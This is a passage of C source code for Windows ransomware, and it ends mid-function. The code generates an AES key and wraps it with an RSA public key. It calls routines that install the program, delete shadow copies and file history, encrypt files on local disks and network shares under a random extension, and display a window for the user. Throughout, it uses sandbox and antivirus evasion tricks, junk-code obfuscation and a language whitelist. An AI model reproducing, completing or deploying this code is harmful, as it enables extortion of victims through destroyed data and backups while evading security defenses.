//

#include "config.h"
#include "r.h"


#include <windows.h>
#include <stdio.h>
#include <string.h>
#include <stdint.h>
#include <malloc.h>
#include <time.h>
#include <wincrypt.h>
#include <tlhelp32.h>

#include <shlwapi.h>
#include <iphlpapi.h>

#include <lm.h>

#include "ApiImport.h"

#pragma warning(disable : 4996)

#ifndef _DEBUG
#pragma optimize("gsy",on)
#pragma comment(linker,"/merge:.rdata=.data")
#pragma comment(linker,"/merge:.text=.data")
//#pragma comment(linker,"/merge:.reloc=.data")

//https://learn.microsoft.com/en-us/cpp/build/reference/section-specify-section-attributes?view=msvc-170
#pragma comment(linker,"/SECTION:.data,RWE")

//#pragma comment(linker,"/BASE:0x500000")


#if _MSC_VER >= 1000
//#pragma comment(linker,"/FILEALIGN:0x200")
#endif
#endif


#pragma comment(lib, "mpr.lib")
#pragma comment(lib, "netapi32.lib")
#pragma comment(lib, "Iphlpapi.lib")


#define MAX_LOADSTRING 100
//#define IDENTIFICATOR_FOR_FILE_OR_REG 0x32AC56BB
//#define IDENTIFICATOR_FOR_AES_KEY_HASH 0x0378A9B8
//#define IDENTIFICATOR_FOR_EXE 0x95BA7816
#define AES128_KEY_LENGTH 16
#define BLOCK_SIZE 16

typedef struct AES128_BLOB {
	BLOBHEADER	header;
	DWORD		key_length;
	BYTE		key_bytes[16];
}AES128_BLOB;


static HINSTANCE GlobhInst;
static HCRYPTPROV GlobhProv;
static LPWSTR* Argv;
static int NumArgs;
static char RandArray1[R_RANDOM_ARRAY_SIZE_3];
static BOOL GlobIsEncrypt;
static BOOL GlobIsEncDecAntiPDM;
//static HCRYPTKEY GlobHKeyForEncryption;
static uint32_t GlobHashAesKey;
static AES128_BLOB GlobCryptAES128Blob;
static HANDLE MutexIsEncryptionInProcess;
static WCHAR* GlobBlacklistedDirsAndFiles;
static WCHAR* GlobBlacklistedExtensions;
static wchar_t RrrExtension[20 + R_RANDOM_ADD_ARRAY_SIZE_2];
static HWND GlobHwndEdit2;
static HWND GlobHwndButton1;
static HWND GlobHwndStaticMain;
static HWND GlobHwnd;
static HWND GlobHwndStatic4;
static WCHAR* GlobDirBuf;
static DWORD GlobDirBufSize;
//static uint32_t IDENTIFICATOR_FOR_FILE_OR_REG;
//static uint32_t IDENTIFICATOR_FOR_AES_KEY_HASH;
//static uint32_t IDENTIFICATOR_FOR_EXE;


static LRESULT CALLBACK RWndProc(HWND, UINT, WPARAM, LPARAM);
static void CALL_TYPE1 RWaitCursorNotMovedTime(DWORD MillisecTime);
static int CALL_TYPE1 RCreateWindowForUser(char* EncryptedKeyBase64);
static BOOL CALL_TYPE2 REncryptOrDecryptFile(wchar_t* FilePath, wchar_t* AddExtension, BOOL IsEncrypt);
static void CALL_TYPE3 RMemXor(void* Dst, void* Src, size_t Len);
static void CALL_TYPE1 REnumFilesAndEncryptOrDecrypt();
static void CALL_TYPE2 REnumDisksAndEncryptOrDecryptFiles(BOOL IsEncrypt);
static int CALL_TYPE3 REncryptAESKeyWithRSAPublicKey(void* SrcDataForEncrypt, size_t SizeSrcDataForEncrypt, char* DestStrBuf, size_t SizeDestStrBuf);
static BOOL CALL_TYPE1 RIsEncryptionRun();
static BOOL CALL_TYPE3 RCreateNameForRegOrFileA(uint32_t Identificator, char* DestString, size_t DestStrSize);
static BOOL CALL_TYPE1 RCreateExtensionNameA(char* DestString, size_t DestStrSize);
static BOOL CALL_TYPE2 RIsNameSetByIdentificatorA(char* Name, uint32_t Identificator);
static BOOL CALL_TYPE3 RIsNameSetByIdentificatorW(wchar_t* Name, uint32_t Identificator);
static BOOL CALL_TYPE2 RCreateNameForRegOrFileW(uint32_t Identificator, wchar_t* DestString, size_t DestStrSize);
static BOOL CALL_TYPE1 ROpenEncryptedDocFile();
static void CALL_TYPE2 RGetDirFromFilePathW(const wchar_t* SrcFilePath, wchar_t* DestDirPath);
static uint32_t CALL_TYPE3 RCalcHash(const uint8_t* ptr, int c_ptr);
static uint32_t CALL_TYPE1 RCalcHashStringLowerCase(const char* str);
static uint32_t CALL_TYPE2 RCalcHashStringLowerCaseW(const wchar_t* ptr);
static BOOL CALL_TYPE1 RRunCmdPromt(PHANDLE stdIn, PHANDLE stdOutErr, PHANDLE hCmdExe);
static void CALL_TYPE2 RCloseCmdPromt(HANDLE stdIn, HANDLE stdOutErr, HANDLE hCmdExe);
static BOOL CALL_TYPE2 RCopyExeFile(const wchar_t* SrcFile, const wchar_t* DestFile, HANDLE cmdStdIn);
static BOOL CALL_TYPE3 RDeleteFileHistoryAndShadowCopy();
static BOOL CALL_TYPE3 RInstallInSystem();
static BOOL CALL_TYPE1 RIsRunningFromInstallDirectory();
static BOOL CALL_TYPE2 RReadParamFromFile(HANDLE hFile, char* Buf, size_t BufSz);
static BOOL CALL_TYPE1 RPutValuesToParamsFile(uint32_t IdentificatorFile, char* EncryptedKeyBuf, char* ExtensionNameBuf, char* HashAesKeyBuf);
static BOOL CALL_TYPE3 RGetValuesFromParamsFile(
	uint32_t IdentificatorFile,
	wchar_t* ExeExtension,
	char* EncryptedKeyBuf,
	size_t EncryptedKeyBufSz,
	char* ExtensionNameBuf,
	size_t ExtensionNameBufSz,
	char* HashAesKeyBuf,
	size_t HashAesKeyBufSz
);

static HCRYPTPROV CALL_TYPE2 RInitCryptoContext();
R_NOINLINE static uint32_t CALL_TYPE2 RDecodeUint32(uint32_t EncryptedVal);
static BOOL CALL_TYPE3 REncryptAES128(void* EncInOutBuf, DWORD EncInOutBufLen);
static void CALL_TYPE1 RInitAES128Blob(uint8_t * Key, DWORD KeyLength);
static void CALL_TYPE3 RCreateProcessAndEncryptOrDecryptFile(wchar_t* FilePath, wchar_t* AddExtension, BOOL IsEncrypt);
static int CALL_TYPE1 RGetInstalledAV();
static DWORD CALL_TYPE3 RCmdPromtReadCommand(HANDLE hCmdPromptOut, void* ReciveBuf, DWORD BufSize);
#ifndef R_WITHOUT_WNET_ENCRYPT
static void CALL_TYPE2 RWNetEnumFiles(LPNETRESOURCEW netRes, BOOL IsEncrypt);
#endif
#ifndef R_WITHOUT_NET_ENCRYPT
static void CALL_TYPE2 RNetEnumFiles(BOOL IsEncrypt);
#endif
#ifndef R_WITHOUT_MOUNT_HIDDEN_VOLUMES
static void CALL_TYPE2 RMountHiddenVolumes();
#endif

#ifndef R_SINGLE_THREAD
static DWORD WINAPI REncryptOrDecryptFileWorker(LPVOID lpThreadParameter);
static void CALL_TYPE1 REncryptOrDecryptFileMultithreading(wchar_t* FilePath, wchar_t* AddExtension, BOOL IsEncrypt);
static inline void CALL_TYPE3 RWaitEndEncryptOrDecryptWork();
#endif

static int CALL_TYPE1 base64_decode(BOOL IsReadEq, const char* src_string, size_t input_length, void* dst_buf, size_t size_dst_buf);
static int CALL_TYPE2 base64_encode(BOOL AddEq, uint8_t* SrcData, size_t SrcDataSize, char* DestStr, size_t DestStrSize);

static void CALL_TYPE3 RLoadImportFunctions();


//https://bitcoin.stackexchange.com/questions/48006/bitcoin-transaction-detection-with-php

//static R_FORCEINLINE int rol(int a, int n) {
//    return _rotl((unsigned int)a, n);
//}
//
////Key 32 byte
//static void xtea3_encipher(unsigned int num_rounds, uint32_t* Source, uint32_t* Dest, uint32_t* Key) {
//    unsigned int i;
//    uint32_t a, b, c, d, sum = 0, t, delta = 0x9E3779B9;
//    sum = 0;
//    a = Source[0] + Key[0];
//    b = Source[1] + Key[1];
//    c = Source[2] + Key[2];
//    d = Source[3] + Key[3];
//    RRandNops(R_RANDOM1, __COUNTER__);
//
//    for (i = 0; i < num_rounds; i++) {
//        a += (((b << 4) + rol(Key[(sum % 4) + 4], b)) ^ (d + sum) ^ ((b >> 5) + rol(Key[sum % 4], b >> 27)));
//        sum += delta;
//        c += (((d << 4) + rol(Key[((sum >> 11) % 4) + 4], d)) ^ (b + sum) ^ ((d >> 5) + rol(Key[(sum >> 11) % 4], d >> 27)));
//        t = a; 
//        a = b; 
//        b = c; 
//        c = d; 
//        d = t;
//    }
//
//    RRandNops(R_RANDOM2, __COUNTER__);
//    Dest[0] = a ^ Key[4];
//    Dest[1] = b ^ Key[5];
//    Dest[2] = c ^ Key[6];
//    Dest[3] = d ^ Key[7];
//}

//static void xtea3_decipher(unsigned int num_rounds, uint32_t* Source, uint32_t* Dest, uint32_t* k) {
//    unsigned int i;
//    uint32_t a, b, c, d, t, delta = 0x9E3779B9, sum = delta * num_rounds;
//    d = Source[3] ^ k[7];
//    c = Source[2] ^ k[6];
//    b = Source[1] ^ k[5];
//    a = Source[0] ^ k[4];
//    for (i = 0; i < num_rounds; i++) {
//        t = d; d = c; c = b; b = a; a = t;
//        c -= (((d << 4) + rol(k[((sum >> 11) % 4) + 4], d)) ^
//            (b + sum) ^ ((d >> 5) + rol(k[(sum >> 11) % 4], d >> 27)));
//        sum -= delta;
//        a -= (((b << 4) + rol(k[(sum % 4) + 4], b)) ^
//            (d + sum) ^ ((b >> 5) + rol(k[sum % 4], b >> 27)));
//    }
//    Dest[3] = d - k[3];
//    Dest[2] = c - k[2];
//    Dest[1] = b - k[1];
//    Dest[0] = a - k[0];
//}

R_NOINLINE static int RAVExit() {
    int* f = NULL;
    *f = 0;
    return RAVExit();
}

static HCRYPTPROV CALL_TYPE2 RInitCryptoContext() {
    HCRYPTPROV phProv;
    RRandNops(R_RANDOM1, __COUNTER__);
    RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)RrrExtension, (DWORD)RrrExtension, (DWORD)GlobHwnd);
    if (!API(CryptAcquireContextW)(&phProv, NULL, NULL, PROV_RSA_AES, 0)) {
		DWORD LastErr = API(GetLastError)();
        //wsprintf(Buf, L"_CryptAcquireContextW(&phProv, NULL, NULL, PROV_RSA_FULL, 0) LastErr %x", LastErr);
        //NTE_KEYSET_ENTRY_BAD
		//MessageBoxW(NULL, Buf, L"", 0);
        //OutputDebugStringW(Buf);
        RRandNops(R_RANDOM2, __COUNTER__);
        if (LastErr == NTE_BAD_KEYSET) {
			//MessageBoxW(NULL, L"NTE_BAD_KEYSET", L"", 0);
            RRandNops(R_RANDOM3, __COUNTER__);
            RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)RrrExtension, (DWORD)RrrExtension, (DWORD)GlobHwndEdit2);
            if (!API(CryptAcquireContextW)(&phProv, NULL, NULL, PROV_RSA_AES, CRYPT_NEWKEYSET)) {
                //wsprintf(Buf, L"LastErr2 %x", _GetLastError());
				//MessageBoxW(NULL, Buf, L"", 0);
                return NULL;
            }
            RRandNops(R_RANDOM4, __COUNTER__);
        } else {
            return NULL;
        }
    }
    RRandNops(R_RANDOM5, __COUNTER__);
    return phProv;
}

static void CALL_TYPE1 RInitAES128Blob(uint8_t * Key, DWORD KeyLength) {
	GlobCryptAES128Blob.header.bType = PLAINTEXTKEYBLOB;
	GlobCryptAES128Blob.header.bVersion = CUR_BLOB_VERSION;
	GlobCryptAES128Blob.header.reserved = 0;
	GlobCryptAES128Blob.header.aiKeyAlg = CALG_AES_128;
	GlobCryptAES128Blob.key_length = KeyLength;
	Rmemcpy(GlobCryptAES128Blob.key_bytes, Key, min(KeyLength, sizeof(GlobCryptAES128Blob.key_bytes)));
}

static BOOL CALL_TYPE3 REncryptAES128(void* EncInOutBuf, DWORD EncInOutBufLen) {
//https://stackoverflow.com/questions/57850242/how-to-use-cryptoapi-in-order-to-encrypt-more-then-one-block-size-of-buffer-with
//https://stackoverflow.com/questions/7985744/simple-aes-encryption-using-winapi
//https://social.msdn.microsoft.com/Forums/vstudio/en-US/c8870649-6f0b-4d00-916b-70161b98b228/crypencrypt-text-with-cryptoapi-aes-128?forum=vcgeneral

	// Create the crypto key struct that Windows needs.
	HCRYPTKEY hKey = NULL;
	if (
		!API(CryptImportKey)(
			GlobhProv,
			&GlobCryptAES128Blob,
			sizeof(GlobCryptAES128Blob),
			NULL,  // hPubKey = not encrypted
			0,     // dwFlags
			&hKey
		)
	) 
	{
		return FALSE;
	}
	RRandNops(R_RANDOM1, __COUNTER__);
	DWORD Len = EncInOutBufLen;
	API(CryptEncrypt)(
		hKey,
		NULL,  // hHash 
		FALSE,  // Final
		0,     // dwFlags
		(BYTE*)EncInOutBuf,
		&Len,
		EncInOutBufLen
	);
	API(CryptDestroyKey)(hKey);
	return TRUE;
}

int APIENTRY wWinMain() {
	DWORD RegType;
	int Base64AesKeyHashLen;
	HMODULE LdDll;
	DWORD RrrExtensionSize;
	DWORD Buf4Size;
	DWORD TickCount2;
	DWORD TickCount1;
	HANDLE Mutex;
	wchar_t PathBuf[MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_1];
	wchar_t TargetPath[MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_2];
	wchar_t Buf3[MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_1];
	wchar_t Buf4[MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_2];
	uint8_t AesKeyForEncryption[AES128_KEY_LENGTH];
	char RrrExtension2[20 + R_RANDOM_ADD_ARRAY_SIZE_2];
	char EncryptedKeyStr[256];
	PROCESS_INFORMATION pi;
	STARTUPINFOW StartInfo;
	SYSTEM_INFO SysInfo;
	BOOL IsRunningForEncrypt;
	int DecodedKeySize;
	uint32_t IDENTIFICATOR_FOR_FILE_OR_REG;
	/*uint32_t IDENTIFICATOR_FOR_AES_KEY_HASH;*/

	RRandNops(R_RANDOM9, __COUNTER__);

	RLoadImportFunctions();

	RRandNops(R_RANDOM2, __COUNTER__);
	NumArgs = 0;
	Argv = API(CommandLineToArgvW)(API(GetCommandLineW)(), &NumArgs);
	RRandNops(R_RANDOM3, __COUNTER__);

	if (NumArgs > 1) {
		// Anti PDM file encryption/decryption
		//For encrypt run with args -e "key" "new extension" "encrypt file path"
		//For decrypt run with args -d "key" "old extension" "decrypt file path"
		if (NumArgs == 5) {
			PathBuf[3] = PathBuf[0] = L'-';
			PathBuf[1] = L'e';
			PathBuf[4] = L'd';
			PathBuf[5] = PathBuf[2] = L'\0';
			if ((IsRunningForEncrypt = (Rwcscmp(Argv[1], PathBuf) == 0)) || (Rwcscmp(Argv[1], PathBuf + 3) == 0)) { 
				//Is running for encrypt or decrypt file
				RRandNops(R_RANDOM5, __COUNTER__);
				GlobhProv = RInitCryptoContext();
				if (GlobhProv == NULL)
					goto lblExit;
				RRandNops(R_RANDOM6, __COUNTER__);

				API(WideCharToMultiByte)(CP_ACP, 0, Argv[2], -1, (char*)Buf3, sizeof(Buf3), NULL, NULL);
				DecodedKeySize = base64_decode(FALSE, (char*)Buf3, 0, AesKeyForEncryption, sizeof(AesKeyForEncryption));
				RRandNops(R_RANDOM8, __COUNTER__);
				if(DecodedKeySize < ((int)sizeof(AesKeyForEncryption)))
					goto lblExit;
				RRandNops(R_RANDOM7, __COUNTER__);
				RInitAES128Blob(AesKeyForEncryption, AES128_KEY_LENGTH);
				REncryptOrDecryptFile(Argv[4], Argv[3], IsRunningForEncrypt);
				goto lblExit;
			}
		}
	}
	/////////////////////////////////////////////////////////////////////////////////////////////////////////////
	//Begin antiheuristic////////////////////////////////////////////////////////////////////////////////////////
	RRandNops(R_RANDOM1, __COUNTER__);
	//RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)RandArray1, (DWORD)TargetPath, (DWORD)PathBuf);
	R_DECRYPT_CONST_STRING(Buf3, R_ENCRYPTED_STRING_FAKE_LIB_NAME);
	LdDll = API(LoadLibraryW)(Buf3);
	if (LdDll != NULL) {
		RAVExit();
	}
	//RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)LdDll, (DWORD)RandArray2, (DWORD)TargetPath);

	API(GetSystemInfo)(&SysInfo);
	RRandNops(R_RANDOM3, __COUNTER__);
	if (SysInfo.dwNumberOfProcessors < 2) {
		RRandNops(R_RANDOM2, __COUNTER__);
		goto lblExit;
	}
	//RRandApiCall(R_RANDOM3, __COUNTER__, (DWORD)&SysInfo, (DWORD)PathBuf, (DWORD)RandArray3);

	char* Arr = API(HeapAlloc)(API(GetProcessHeap)(), 0, 1024 * 1024 * 300 + (R_RANDOM1 % 4096)); //alloc 300 MBytes
	RRandNops(R_RANDOM4, __COUNTER__);
	if (Arr == NULL) {
		RAVExit();
	}
	
	//RRandApiCall(R_RANDOM4, __COUNTER__, (DWORD)Arr, (DWORD)&SysInfo, (DWORD)TargetPath);
	TickCount1 = API(GetTickCount)();
	RRandNops(R_RANDOM5, __COUNTER__);
	API(Sleep)(300);
	TickCount2 = API(GetTickCount)();
	if ((TickCount2 - TickCount1) < 200) {
		RAVExit();
	}
	RRandNops(R_RANDOM5, __COUNTER__);
	RRandApiCall(R_RANDOM5, __COUNTER__, TickCount2, TickCount1, (DWORD)Arr);
	API(SetLastError)(ERROR_SUCCESS);

	R_DECRYPT_CONST_STRING(Buf3, R_ENCRYPTED_STRING_MUTEX_NAME1);
	Mutex = API(CreateMutexW)(NULL, TRUE, Buf3);
	if (API(GetLastError)() != ERROR_ALREADY_EXISTS) {
	lblRunThisExeAgain:;
		RRandNops(R_RANDOM6, __COUNTER__);
		//RRandApiCall(R_RANDOM1, __COUNTER__, TickCount2, TickCount1, (DWORD)Arr);
		Rmemset(&pi, 0, sizeof(pi));
		RRandNops(R_RANDOM7, __COUNTER__);
		Rmemset(&StartInfo, 0, sizeof(StartInfo));
		StartInfo.cb = sizeof(StartInfo);
		API(CreateProcessW)(Argv[0], NULL, NULL, NULL, FALSE, 0, NULL, NULL, &StartInfo, &pi);
		API(Sleep)(1200);
		goto lblExit;
	}

	Rmemset(Arr, 0, 1024 * 1024 * 300 + (R_RANDOM1 % 4096));
	RRandNops(R_RANDOM8, __COUNTER__);
	API(HeapFree)(API(GetProcessHeap)(), 0, Arr);
	//End antiheuristic///////////////////////////////////////////////////////////////////////////////////////////
	//////////////////////////////////////////////////////////////////////////////////////////////////////////////

	RRandApiCall(R_RANDOM10, __COUNTER__, (DWORD)GlobHwndEdit2, (DWORD)Arr, (DWORD)Buf4);

	GlobhInst = API(GetModuleHandleW)(NULL);
	RRandNops(R_RANDOM2, __COUNTER__);
	GlobhProv = RInitCryptoContext();

	RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)EncryptedKeyStr, (DWORD)GlobHwndEdit2, (DWORD)Buf4);
	if (GlobhProv == NULL)
		goto lblExit;
	RRandApiCall(R_RANDOM7, __COUNTER__, (DWORD)Buf4, (DWORD)RandArray1, TickCount1);

#ifdef R_IS_ENABLE_LANG_WHITELIST
	LANGID LangUI = API(GetSystemDefaultUILanguage)();
	switch (PRIMARYLANGID(LangUI) ^ R_LANGID_XOR) { //LANG_ENGLISH for example
	R_LANGUAGES_FOR_NOT_INSTALL {
		RRandNops(R_RANDOM9, __COUNTER__);
		RRandApiCall(R_RANDOM3, __COUNTER__, (DWORD)RrrExtension, (DWORD)GlobHwndButton1, (DWORD)Buf4);
		ROpenEncryptedDocFile();
		goto lblExit;
		}
	}
#endif

	if (!RIsRunningFromInstallDirectory()) { //If running by user
		RInstallInSystem();
		RRandNops(R_RANDOM9, __COUNTER__);
		RRandApiCall(R_RANDOM3, __COUNTER__, (DWORD)RrrExtension, (DWORD)GlobHwndButton1, (DWORD)Buf4);
		ROpenEncryptedDocFile();
		goto lblExit;
	}
	//Is program running by autostart

	RRandNops(R_RANDOM6, __COUNTER__);
	RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)RrrExtension, (DWORD)GlobHwndButton1, (DWORD)Buf4);

	//Alloc buffer for enum files 
	GlobDirBufSize = 1024 * 16 + R_RANDOM_ADD_ARRAY_SIZE_1;
	GlobDirBuf = API(HeapAlloc)(API(GetProcessHeap)(), 0, GlobDirBufSize);

	//R_DECRYPT_CONST_STRING(Buf4, R_ENCRYPTED_STRING_SOFTWARE); //Software
	RRandNops(R_RANDOM7, __COUNTER__);

	RRandApiCall(R_RANDOM3, __COUNTER__, (DWORD)RrrExtension, (DWORD)GlobHwndButton1, (DWORD)GlobDirBufSize);
	EncryptedKeyStr[0] = '\0';


	IDENTIFICATOR_FOR_FILE_OR_REG = RDecodeUint32(IDENTIFICATOR_FOR_FILE_OR_REG_V);

	if (
		RGetValuesFromParamsFile(
			IDENTIFICATOR_FOR_FILE_OR_REG,
			NULL,
			EncryptedKeyStr, 
			sizeof(EncryptedKeyStr),
			RrrExtension2,
			sizeof(RrrExtension2),
			(char*)Buf4,
			sizeof(Buf4)
		)
	) { //Is have param file(is pc has been encrypted)
		API(MultiByteToWideChar)(CP_OEMCP, 0, RrrExtension2, -1, RrrExtension, sizeof(RrrExtension));
		RRandApiCall(R_RANDOM4, __COUNTER__, (DWORD)RrrExtension, (DWORD)GlobHwndButton1, (DWORD)GlobDirBufSize);
		if (base64_decode(FALSE, (char*)Buf4, 0, &GlobHashAesKey, sizeof(GlobHashAesKey)) != sizeof(GlobHashAesKey)) //Decode key hash
			GlobHashAesKey = 0;
		RRandNops(R_RANDOM10, __COUNTER__);
		if (RIsEncryptionRun())
			goto lblExit;
		RRandNops(R_RANDOM2, __COUNTER__);
		RCreateWindowForUser(EncryptedKeyStr);
		goto lblExit;
	}
	RRandNops(R_RANDOM1, __COUNTER__);
#ifdef R_WAIT_TIME_BEFORE_ENCRYPT
	API(Sleep)(R_WAIT_TIME_BEFORE_ENCRYPT); //Wait before encrypt
#endif
#ifdef R_WAIT_CURSOR_NOT_MOVED_TIME_BEFORE_ENCRYPT
	RWaitCursorNotMovedTime(R_WAIT_CURSOR_NOT_MOVED_TIME_BEFORE_ENCRYPT + (((DWORD)R_RANDOM2) % 100));
#endif
	RRandNops(R_RANDOM8, __COUNTER__);
	RRandApiCall(R_RANDOM5, __COUNTER__, (DWORD)RrrExtension, (DWORD)GlobHwndButton1, (DWORD)Buf3);
	if (!API(CryptGenRandom)(GlobhProv, AES128_KEY_LENGTH, AesKeyForEncryption)) {
		//MessageBoxW(NULL, L"_CryptGenRandom() return FALSE", L"", 0);
		goto lblExit;
	}
	RInitAES128Blob(AesKeyForEncryption, AES128_KEY_LENGTH);
	RRandNops(R_RANDOM9, __COUNTER__);
	int KeyBase64Len = REncryptAESKeyWithRSAPublicKey(AesKeyForEncryption, AES128_KEY_LENGTH, EncryptedKeyStr, sizeof(EncryptedKeyStr));
	if (KeyBase64Len == -1) {
		//MessageBoxW(NULL, L"REncryptAESKeyWithRSAPublicKey() return -1", L"", 0);
		goto lblExit;
	}
	RIsEncryptionRun();

	RRandApiCall(R_RANDOM5, __COUNTER__, (DWORD)RrrExtension, (DWORD)GlobHwndButton1, (DWORD)RrrExtension2);

	////Begin adding param in file
	RCreateExtensionNameA(RrrExtension2, sizeof(RrrExtension2));
	API(MultiByteToWideChar)(CP_OEMCP, 0, RrrExtension2, -1, RrrExtension, sizeof(RrrExtension));

	GlobHashAesKey = RCalcHash(AesKeyForEncryption, AES128_KEY_LENGTH);
	Rmemset(AesKeyForEncryption, 0, AES128_KEY_LENGTH);
	RRandNops(R_RANDOM6, __COUNTER__);
	Base64AesKeyHashLen = base64_encode(FALSE, &GlobHashAesKey, sizeof(GlobHashAesKey), (char*)Buf4, sizeof(Buf4));
	RRandApiCall(R_RANDOM6, __COUNTER__, (DWORD)RrrExtension, (DWORD)AesKeyForEncryption, (DWORD)GlobDirBufSize);
	RPutValuesToParamsFile(
		IDENTIFICATOR_FOR_FILE_OR_REG,
		EncryptedKeyStr,
		RrrExtension2,
		(char*)Buf4
	);

	RRandNops(R_RANDOM5, __COUNTER__);
	RDeleteFileHistoryAndShadowCopy();
#ifndef _DEBUG
# ifdef R_COMPILE_IN_NON_TESTED
	REnumDisksAndEncryptOrDecryptFiles(TRUE);
# endif
#endif
	API(CloseHandle)(MutexIsEncryptionInProcess);
	goto lblRunThisExeAgain; //For hide key, run exe again
lblExit:
	API(ExitProcess)(0);
	return 0;
}

static BOOL CALL_TYPE3 RCreateNameForRegOrFileA(uint32_t Identificator, char* DestString, size_t DestStrSize) {
	uint32_t Val[2];
	RRandNops(R_RANDOM1, __COUNTER__);
	if (!API(CryptGenRandom)(GlobhProv, sizeof(Val[0]), &(Val[0])))
		return FALSE;
	RRandNops(R_RANDOM2, __COUNTER__);
	Val[1] = Val[0] ^ Identificator;
	RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)Identificator, (DWORD)DestString, (DWORD)Val);
	base64_encode(FALSE, Val, sizeof(Val), DestString, DestStrSize);
	return TRUE;
}

static BOOL CALL_TYPE2 RCreateNameForRegOrFileW(uint32_t Identificator, wchar_t* DestString, size_t DestStrSize) {
	char Str[32 + R_RANDOM_ADD_ARRAY_SIZE_1];
	RRandNops(R_RANDOM1, __COUNTER__);
	Str[0] = '\0';
	RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)Identificator, (DWORD)DestString, (DWORD)Str);
	RCreateNameForRegOrFileA(Identificator, Str, 32);
	RRandNops(R_RANDOM2, __COUNTER__);
	return API(MultiByteToWideChar)(CP_ACP, 0, Str, -1, DestString, DestStrSize) > 0;
}

static BOOL CALL_TYPE1 RCreateExtensionNameA(char* DestString, size_t DestStrSize) {
	uint16_t Val;
	RRandNops(R_RANDOM1, __COUNTER__);
	RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)&Val, (DWORD)DestString, (DWORD)DestStrSize);
	if (!API(CryptGenRandom)(GlobhProv, sizeof(Val), &Val))
		return FALSE;
	DestString[0] = '.';
	RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)&Val, (DWORD)DestString, (DWORD)DestStrSize);
	base64_encode(FALSE, &Val, sizeof(Val), DestString + 1, DestStrSize - 1);
	RRandNops(R_RANDOM2, __COUNTER__);
	return TRUE;
}

static BOOL CALL_TYPE3 RIsNameSetByIdentificatorW(wchar_t* Name, uint32_t Identificator) {
	char Buf2[MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_2];
	Buf2[0] = '\0';
	RRandNops(R_RANDOM3, __COUNTER__);
	API(WideCharToMultiByte)(CP_ACP, 0, Name, -1, Buf2, sizeof(Buf2), NULL, NULL);
	RRandNops(R_RANDOM3, __COUNTER__);
	return RIsNameSetByIdentificatorA(Buf2, Identificator);
}

static BOOL CALL_TYPE2 RIsNameSetByIdentificatorA(char* Name, uint32_t Identificator) {
	uint32_t ExpectedVals[2];
	RRandNops(R_RANDOM3, __COUNTER__);
	if (base64_decode(FALSE, Name, 0, ExpectedVals, sizeof(ExpectedVals)) != ((int)sizeof(ExpectedVals)))
		return FALSE;
	RRandNops(R_RANDOM8, __COUNTER__);
	return (ExpectedVals[0] ^ Identificator) == ExpectedVals[1];
}

static BOOL CALL_TYPE3 RGetValuesFromParamsFile(
	uint32_t IdentificatorFile,
	wchar_t* ExeExtension,
	char* EncryptedKeyBuf,
	size_t EncryptedKeyBufSz,
	char* ExtensionNameBuf,
	size_t ExtensionNameBufSz,
	char* HashAesKeyBuf,
	size_t HashAesKeyBufSz
) {
	HANDLE hEnumFile, hFile;
	WIN32_FIND_DATAW FindData;
	wchar_t Buf[MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_1];
	wchar_t Buf2[MAX_PATH + R_RANDOM_ADD_ARRAY_SIZE_2];
	BOOL IsHave = FALSE;

	RRandNops(R_RANDOM7, __COUNTER__);
	RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)Buf, (DWORD)Buf2, (DWORD)&FindData);
	R_DECRYPT_CONST_STRING(Buf, R_ENCRYPTED_STRING_APPDATA_SLASH); //L"%APPDATA%\\" 
	API(ExpandEnvironmentStringsW)(Buf, Buf2, sizeof(Buf2) / sizeof(Buf2[0]));
	Rwcscatchr(Buf2, L'*');
	RRandNops(R_RANDOM1, __COUNTER__);
	RRandApiCall(R_RANDOM1, __COUNTER__, (DWORD)Buf, (DWORD)Buf2, (DWORD)&FindData);
	hEnumFile = API(FindFirstFileW)(Buf2, &FindData);
	if (hEnumFile == INVALID_HANDLE_VALUE)
		return FALSE;
	do {
		RRandNops(R_RANDOM1, __COUNTER__);

		if (!(FindData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) {
			if (ExeExtension) {
				int l = Rwcslen(FindData.cFileName);
				int d = Rwcslen(ExeExtension);
				RRandNops(R_RANDOM2, __COUNTER__);
				l -= d;
				if ((l >= 0) && (Rwcsicmp(FindData.cFileName + l, ExeExtension) == 0)) {
					wchar_t t = FindData.cFileName[l];
					FindData.cFileName[l] = L'\0';
					if (RIsNameSetByIdentificatorW(FindData.cFileName, IdentificatorFile)) {
						API(FindClose)(hEnumFile);
						RRandNops(R_RANDOM2, __COUNTER__);
						return TRUE;
					}
					FindData.cFileName[l] = t;
				}
			} else if (RIsNameSetByIdentificatorW(FindData.cFileName, IdentificatorFile)) {
				Rwcscpy(Buf2 + Rwcslen(Buf2) - 1, FindData.cFileName);
				IsHave = TRUE;
				break;
			}
		}
	} while (API(FindNextFileW)(hEnumFile, &FindData));

	RRandApiCall(R_RANDOM2, __COUNTER__, (DWORD)Buf, (DWORD)Buf2, (DWORD)&FindData);

	API(FindClose)(hEnumFile);

	if ((!IsHave) || (ExeExtension != NULL))
		return FALSE;

	RRandApiCall(R_RANDOM3, __COUNTER__, (DWORD)Buf, (DWORD)Buf2, (DWORD)&FindData);

	hFile = API(CreateFileW)(
		Buf2,
		GENERIC_READ,
		FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
		NULL,
		OPEN_EXISTING,
		FILE_ATTRIBUTE_NORMAL | FILE_FLAG_RANDOM_ACCESS,
		NULL
	);
	RRandNops(R_RANDOM3, __COUNTER__);
	if ((hFile == NULL) || (hFile == INVALID_HANDLE_VALUE))
		return FALSE;

	RRandApiCall(R_RANDOM4, __COUNTER__, (DWORD)Buf, (DWORD)Buf2, (DWORD)&FindData);

	if (!RReadParamFromFile(hFile, EncryptedKeyBuf, EncryptedKeyBufSz)) {
		API(CloseHandle)(hFile);
